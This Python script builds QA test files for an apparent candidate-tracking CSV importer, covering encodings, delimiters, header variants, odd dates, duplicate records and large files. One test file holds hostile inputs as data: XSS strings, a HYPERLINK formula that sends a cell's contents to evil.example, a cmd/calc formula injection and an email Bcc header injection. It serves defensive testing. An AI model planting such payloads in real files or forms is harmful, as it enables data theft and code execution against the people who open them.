# Makes the QA round 2 test files from the sample, into out/qa-2/files/.
#   python qa/round-2/make_files.py
# Each file is small and named for what it tests. Made-up names and addresses only.
import csv, io, os, random

SRC = 'samples/discovered-sample.csv'
OUT = 'out/qa-2/files'
os.makedirs(OUT, exist_ok=True)
raw = open(SRC, encoding='utf-8').read()
rows = list(csv.reader(io.StringIO(raw)))
HEAD, DATA = rows[0], rows[1:]


def write(name, head, data, enc='utf-8', nl='\n', delim=',', bom=False, trailing_nl=True):
    buf = io.StringIO()
    w = csv.writer(buf, delimiter=delim, lineterminator=nl)
    if head is not None:
        w.writerow(head)
    w.writerows(data)
    text = buf.getvalue()
    if not trailing_nl:
        text = text[:-len(nl)]
    data_bytes = text.encode(enc)
    if bom:
        data_bytes = '\ufeff'.encode(enc) + data_bytes if enc.startswith('utf-16') else b'\xef\xbb\xbf' + data_bytes
    open(os.path.join(OUT, name), 'wb').write(data_bytes)


def row(name, email, job, mgr, status, date, score=''):
    return [name, email, job, mgr, status, date, score]


# --- R3: a colleague's second export the same morning --------------------------
second = [r[:] for r in DATA]
second[0][4], second[0][5] = 'Offer Sent', '2026-11-30'         # Kai Lopez moved on (Dana)
second.append(row('Zoe Park', 'zoe.park@example.com', 'Office Assistant', 'Dana Wu', 'New candidate', '2026-11-20'))
write('second-export-same-morning.csv', HEAD, second)
# the same data, only the row order changed (a re-export sorted differently)
reordered = DATA[::-1]
write('same-data-reordered.csv', HEAD, reordered)
# byte-for-byte the same, another name
import shutil; shutil.copyfile(SRC, os.path.join(OUT, 'discovered-sample (1).csv'))
# the same rows with Windows line endings
write('sample-crlf.csv', HEAD, DATA, nl='\r\n')
# second export where only Mike's candidates changed
mike = [r[:] for r in DATA]
mike[1][5] = '2026-11-29'  # Lena Lee (Mike) now has a date
write('second-export-mike-only.csv', HEAD, mike)

# --- week 2 and week 3 -------------------------------------------------------------
def shift(d, days):
    import datetime as dt, re
    m = re.fullmatch(r'(\d{4})-(\d{2})-(\d{2})', d)
    if not m:
        return d
    x = dt.date(int(m[1]), int(m[2]), int(m[3])) + dt.timedelta(days=days)
    return x.isoformat()

week2 = [row(r[0], r[1], r[2], r[3], r[4], shift(r[5], 7), r[6]) for r in DATA if r[5][:4] == '2026' and '-' in r[5]]
write('week2-export.csv', HEAD, week2)
week3 = [r[:] for r in week2]
week3.append(row('Omar Haddad', 'omar.haddad@example.com', 'Roofer', 'Lee Chang', 'New candidate', '2026-12-01'))
week3.append(row('Ines Ruiz', 'ines.ruiz@example.com', 'Roofer', 'Lee Chang', 'Phone Screen', '2026-12-10'))
write('week3-new-manager-new-status.csv', HEAD, week3)

print('wrote', len(os.listdir(OUT)), 'files to', OUT)

# --- R3a: a second export where Dana has three new stuck candidates ---------------
more = [r[:] for r in DATA]
more += [row('Yara Bell', 'yara.bell@example.com', 'Office Assistant', 'Dana Wu', 'Offer Sent', '2026-11-12'),
         row('Xavi Cole', 'xavi.cole@example.com', 'Customer Service Rep', 'Dana Wu', 'Interview Scheduled', '2026-11-13'),
         row('Wren Diaz', 'wren.diaz@example.com', 'Office Assistant', 'Dana Wu', 'Assessment Completed', '2026-11-14')]
write('second-export-3-new-for-dana.csv', HEAD, more)
print('wrote R3a file')

# --- F: real-life file shapes ---------------------------------------------------
H = HEAD
base = [row('Ann Ames', 'ann@example.com', 'Plumber', 'Dana Wu', 'Offer Sent', '2026-11-10'),
        row('Bob Burr', 'bob@example.com', 'Plumber', 'Mike Torres', 'New candidate', '2026-11-12'),
        row('Cy Cole', 'cy@example.com', 'Roofer', 'Dana Wu', 'Interview Scheduled', '2026-11-29')]
write('F7-utf8-bom.csv', H, base, bom=True)
write('F8-cr-only.csv', H, base, nl='\r')
write('F5-semicolon.csv', H, base, delim=';')
write('F6-tabs.tsv', H, base, delim='\t')
write('F6-tabs.txt', H, base, delim='\t')
write('F4-utf16-tabs.txt', H, base, enc='utf-16-le', delim='\t', bom=True)
write('F9-quoted.csv', H, [row('Dee, Jr.', 'dee@example.com', 'Plumber, Senior', 'Dana Wu', 'Offer Sent', '2026-11-10'),
                          row('Eve "Evie" Earl', 'eve@example.com', 'Line one\nline two', 'Dana Wu', 'Offer Sent', '2026-11-10'),
                          row('Fay Fox', 'fay@example.com', 'Roofer', 'Mike Torres', 'Offer Sent', '2026-11-10')])
write('F10-extra-columns.csv', H + ['Phone', 'Notes', 'Source'], [r + ['555-0100', 'note, with comma', 'Indeed'] for r in base])
write('F11-no-status.csv', [h for h in H if h != 'Status'], [[c for i, c in enumerate(r) if i != 4] for r in base])
write('F12-no-name-no-email.csv', [h for h in H if h not in ('Candidate Name', 'Email')], [r[2:] for r in base])
write('F13-no-status-date.csv', [h for h in H if h != 'Status Date'], [[c for i, c in enumerate(r) if i != 5] for r in base])
write('F14-renamed-columns.csv', ['Full Name', 'Email Address', 'Position', 'Manager', 'Stage', 'Last Status Change', 'Score'], base)
write('F15-other-order.csv', [H[i] for i in (4, 5, 0, 3, 2, 1, 6)], [[r[i] for i in (4, 5, 0, 3, 2, 1, 6)] for r in base])
write('F16-odd-headers.csv', [' CANDIDATE_NAME ', 'e-mail', 'job title', 'hiring-manager', 'STATUS', 'status_date', 'Assessment score'], base)
write('F16b-headers-unknown.csv', ['Applicant', 'Contact', 'Opening', 'Owner', 'Pipeline Stage', 'Updated', 'Score'], base)
write('F17-two-status-columns.csv', H + ['Status'], [r + ['Rejected'] for r in base])
write('F18-title-line.csv', None, [['Discovered export - Acme Home Services - 30 Nov 2026'], []] + [H] + base)
write('F19-blank-lines.csv', None, [[]] + [H] + [base[0], [], ['', '', '', '', '', '', ''], base[1], [',,,'], base[2], [], []])
write('F20-spaces.csv', H, [row(' Ann Ames ', ' ann@example.com', 'Plumber ', ' Dana Wu', 'Offer Sent ', ' 2026-11-10 '),
                           row('Bob Burr', 'bob@example.com', 'Plumber', 'Dana  Wu', 'Offer  Sent', '2026-11-10')])
write('F21-unknown-status.csv', H, base + [row('Gil Gray', 'gil@example.com', 'Roofer', 'Dana Wu', 'Phone Screen', '2026-11-10'),
                                         row('Hal Hart', 'hal@example.com', 'Roofer', 'Dana Wu', '', '2026-11-10')])
write('F22-status-case.csv', H, [row('Ivy Ito', 'ivy@example.com', 'Roofer', 'Dana Wu', 'offer sent', '2026-11-10'),
                                row('Jay Jones', 'jay@example.com', 'Roofer', 'Dana Wu', 'OFFER SENT', '2026-11-10'),
                                row('Kim Kay', 'kim@example.com', 'Roofer', 'Dana Wu', 'Offer-Sent', '2026-11-10'),
                                row('Lou Lam', 'lou@example.com', 'Roofer', 'Dana Wu', 'interview scheduled', '2026-11-10'),
                                row('Max Moe', 'max@example.com', 'Roofer', 'Dana Wu', 'HIRED', '2026-11-10')])
odd = ['2026-02-30', '31/04/2026', 'yesterday', 'Nov 12', '2026/11/12', '12.11.2026', '12-Nov-26', '46338',
       '2026-11-12 14:30', '2026-11-12T23:30:00Z', '11/12/26', 'November 12, 2026', '12 November 2026', 'Thu 12 Nov 2026',
       '2026-11-12T00:30:00+14:00', '0000-00-00', '2026-13-01', '13/13/2026', '1/2/2026', '2026-1-5', 'N/A', '-',
       '12 Nov', '12/11', '2026-11-31', 'Sept 3 2026', '3 Sept 2026', '29 Feb 2028', '29 Feb 2027', '2028-02-29', '2027-02-29']
write('F23-odd-dates.csv', H, [row(f'Date{i:02d} Person', f'date{i:02d}@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', d) for i, d in enumerate(odd)])
write('F24-day-first.csv', H, [row('Nia Day', 'nia@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '25/11/2026'),
                              row('Oli Day', 'oli@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '03/11/2026'),
                              row('Pam Day', 'pam@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '11/03/2026'),
                              row('Quin Day', 'quin@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '12/11/2026')])
write('F25-future-date.csv', H, base + [row('Ray Future', 'ray@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-12-25'),
                                      row('Sue Future', 'sue@example.com', 'Roofer', 'Dana Wu', 'New candidate', '2027-06-01')])
write('F26-very-old.csv', H, base + [row('Ted Old', 'ted@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '1999-01-01'),
                                   row('Uma Old', 'uma@example.com', 'Roofer', 'Dana Wu', 'On Hold', '2026-08-01')])
write('F29-header-only.csv', H, [])
open(os.path.join(OUT, 'F28-empty.csv'), 'wb').write(b'')
open(os.path.join(OUT, 'F28-prose.txt'), 'w').write('Hi team,\nPlease find attached the candidates.\nThanks, Pat\n')
open(os.path.join(OUT, 'F28-prose.csv'), 'w').write('Hi team,\nPlease find attached the candidates.\nThanks, Pat\n')
open(os.path.join(OUT, 'F28-fake.csv'), 'wb').write(b'%PDF-1.4\n%\xe2\xe3\xcf\xd3\n1 0 obj<<>>endobj\n' + bytes(range(256)) * 4)
open(os.path.join(OUT, 'F28-picture.png'), 'wb').write(b'\x89PNG\r\n\x1a\n' + bytes(200))
open(os.path.join(OUT, 'F28-picture-renamed.xlsx'), 'wb').write(b'\x89PNG\r\n\x1a\n' + bytes(200))
write('F34-name \U0001F600 émoji ' + 'long' * 30 + '.csv', H, base)

# --- P: people data ---------------------------------------------------------------
write('P1-three-copies.csv', H, [base[0]] * 3 + base[1:])
write('P2-same-job-two-records.csv', H, [row('Vic Vale', 'vic@example.com', 'Plumber', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                                        row('Vic Vale', 'vic@example.com', 'Plumber', 'Dana Wu', 'New candidate', '2026-11-28'),
                                        row('Wes West', 'wes@example.com', 'Plumber', 'Dana Wu', 'Interview Scheduled', '2026-11-20'),
                                        row('Wes West', 'wes@example.com', 'Plumber', 'Dana Wu', 'Interview Scheduled', '2026-11-05'),
                                        row('Xia Xu', '', 'Plumber', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                                        row('Xia Xu', '', 'Plumber', 'Dana Wu', 'Rejected', '2026-11-20')])
write('P3-email-name-mismatch.csv', H, [row('Yan Young', 'shared@example.com', 'Plumber', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                                       row('Zed Zane', 'shared@example.com', 'Plumber', 'Dana Wu', 'New candidate', '2026-11-20'),
                                       row('Amy Ash', 'amy1@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                                       row('Amy Ash', 'amy2@example.com', 'Roofer', 'Dana Wu', 'New candidate', '2026-11-20'),
                                       row('Bea Bay', 'BEA@Example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                                       row('Bea Bay', 'bea@example.com', 'Roofer', 'Dana Wu', 'New candidate', '2026-11-20')])
write('P6-manager-spellings.csv', H, [row('Cal One', 'c1@example.com', 'Roofer', 'Mike Torres', 'Offer Sent', '2026-11-01'),
                                     row('Cal Two', 'c2@example.com', 'Roofer', 'Mike T', 'Offer Sent', '2026-11-01'),
                                     row('Cal Three', 'c3@example.com', 'Roofer', 'mike torres', 'Offer Sent', '2026-11-01'),
                                     row('Cal Four', 'c4@example.com', 'Roofer', ' Mike  Torres ', 'Offer Sent', '2026-11-01'),
                                     row('Cal Five', 'c5@example.com', 'Roofer', 'Torres, Mike', 'Offer Sent', '2026-11-01'),
                                     row('Cal Six', 'c6@example.com', 'Roofer', 'mike.torres@acme-homes.test', 'Offer Sent', '2026-11-01')])
write('P7-same-first-name.csv', H, [row('Dot One', 'd1@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                                   row('Dot Two', 'd2@example.com', 'Roofer', 'Dana Smith', 'Offer Sent', '2026-11-01'),
                                   row('Dot Three', 'd3@example.com', 'Roofer', 'Pat Office', 'Offer Sent', '2026-11-01'),
                                   row('Dot Four', 'd4@example.com', 'Roofer', 'You', 'Offer Sent', '2026-11-01'),
                                   row('Dot Five', 'd5@example.com', 'Roofer', 'No manager', 'Offer Sent', '2026-11-01')])
write('P9-accents-emoji.csv', H, [row('José Núñez', 'jose@example.com', 'Plomero', 'Zoë Müller', 'Offer Sent', '2026-11-01'),
                                 row("Siobhán O'Brien", 'siobhan@example.com', 'Roofer', 'Zoë Müller', 'Offer Sent', '2026-11-01'),
                                 row('Søren Ångström', 'soren@example.com', 'Roofer', 'Zoë Müller', 'Offer Sent', '2026-11-01'),
                                 row('Ana 🔧 Plumber', 'ana.e@example.com', 'Roofer 🏠', 'Zoë Müller', 'Offer Sent', '2026-11-01'),
                                 row('محمد علي', 'mohammed@example.com', 'Roofer', 'Zoë Müller', 'Offer Sent', '2026-11-01'),
                                 row('王小明', 'wang@example.com', 'Roofer', 'Zoë Müller', 'Offer Sent', '2026-11-01'),
                                 row('Łukasz Żółć', 'lukasz@example.com', 'Roofer', "D'Arcy O'Neil", 'Offer Sent', '2026-11-01')])
long = 'Bartholomew-Maximilian ' * 13
write('P10-very-long.csv', H, [row(long.strip(), 'long@example.com', 'Senior ' * 40 + 'Plumber', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                              row('Norm Al', 'n' * 200 + '@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-11-01')])
write('P11-code-like.csv', H, [row('<script>alert(1)</script>', 'x1@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                              row('<img src=x onerror=alert(2)>', 'x2@example.com', '<b>Bold</b> job', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                              row('=HYPERLINK("http://evil.example/?"&A1,"Click")', 'x3@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                              row('+cmd|\' /C calc\'!A0', 'x4@example.com', '=1+1', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                              row('{manager_name} {office_manager_name}', 'x5@example.com', '{as_of_date}', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                              row('Eve Mail', 'eve@example.com?cc=boss@evil.example', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                              row('Line\r\nBreak', 'x7@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                              row('-2+3', 'x8@example.com', '@SUM(A1)', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                              row('Mal Mgr', 'x9@example.com', 'Roofer', '<img src=x onerror=alert(3)>', 'Offer Sent', '2026-11-01'),
                              row('Hdr Inj', 'x10@example.com', 'Roofer', 'Evil\r\nBcc: spy@evil.example', 'Offer Sent', '2026-11-01')])
write('P12-missing-name-email.csv', H, [row('', 'only.email@example.com', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                                       row('Only Name', '', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                                       row('', '', 'Roofer', 'Dana Wu', 'Offer Sent', '2026-11-01'),
                                       row('', '', '', '', 'Offer Sent', '')])
# --- F27: large files -------------------------------------------------------------
random.seed(7)
FIRST = ['Ana', 'Ben', 'Cara', 'Dev', 'Eli', 'Fay', 'Gus', 'Hana', 'Ivan', 'Jade', 'Kai', 'Lena', 'Marco', 'Nia', 'Omar', 'Pia']
LAST = ['Lee', 'Kim', 'Lopez', 'Patel', 'Smith', 'Brown', 'Garcia', 'Nguyen', 'Reyes', 'Santos']
STAT = ['New candidate', 'Send Assessment', 'Assessment Completed', 'Interview Requested', 'Interview Scheduled', 'Offer Sent', 'On Hold', 'Hired', 'Rejected', 'Phone Screen']
MGRS = ['Dana Wu', 'Mike Torres', 'Lee Chang', 'Ola Berg', 'Raj Iyer', '', 'Sam Ortiz', 'Tess Ng']
JOBS = ['Plumber', 'HVAC Technician', 'Electrician', 'Office Assistant', 'Roofer', 'Customer Service Rep']
def big(n):
    out = []
    for i in range(n):
        f, l = random.choice(FIRST), random.choice(LAST)
        day = random.randint(1, 60)
        import datetime as dt
        d = (dt.date(2026, 11, 30) - dt.timedelta(days=day)).isoformat() if random.random() > 0.03 else ''
        out.append(row(f'{f} {l} {i}', f'{f}.{l}.{i}@example.com'.lower(), random.choice(JOBS), random.choice(MGRS),
                       random.choice(STAT), d, str(random.randint(40, 99)) if random.random() < 0.3 else ''))
    return out
for n in (5000, 20000, 100000):
    write(f'F27-big-{n}.csv', H, big(n))
print('wrote', len(os.listdir(OUT)), 'files')
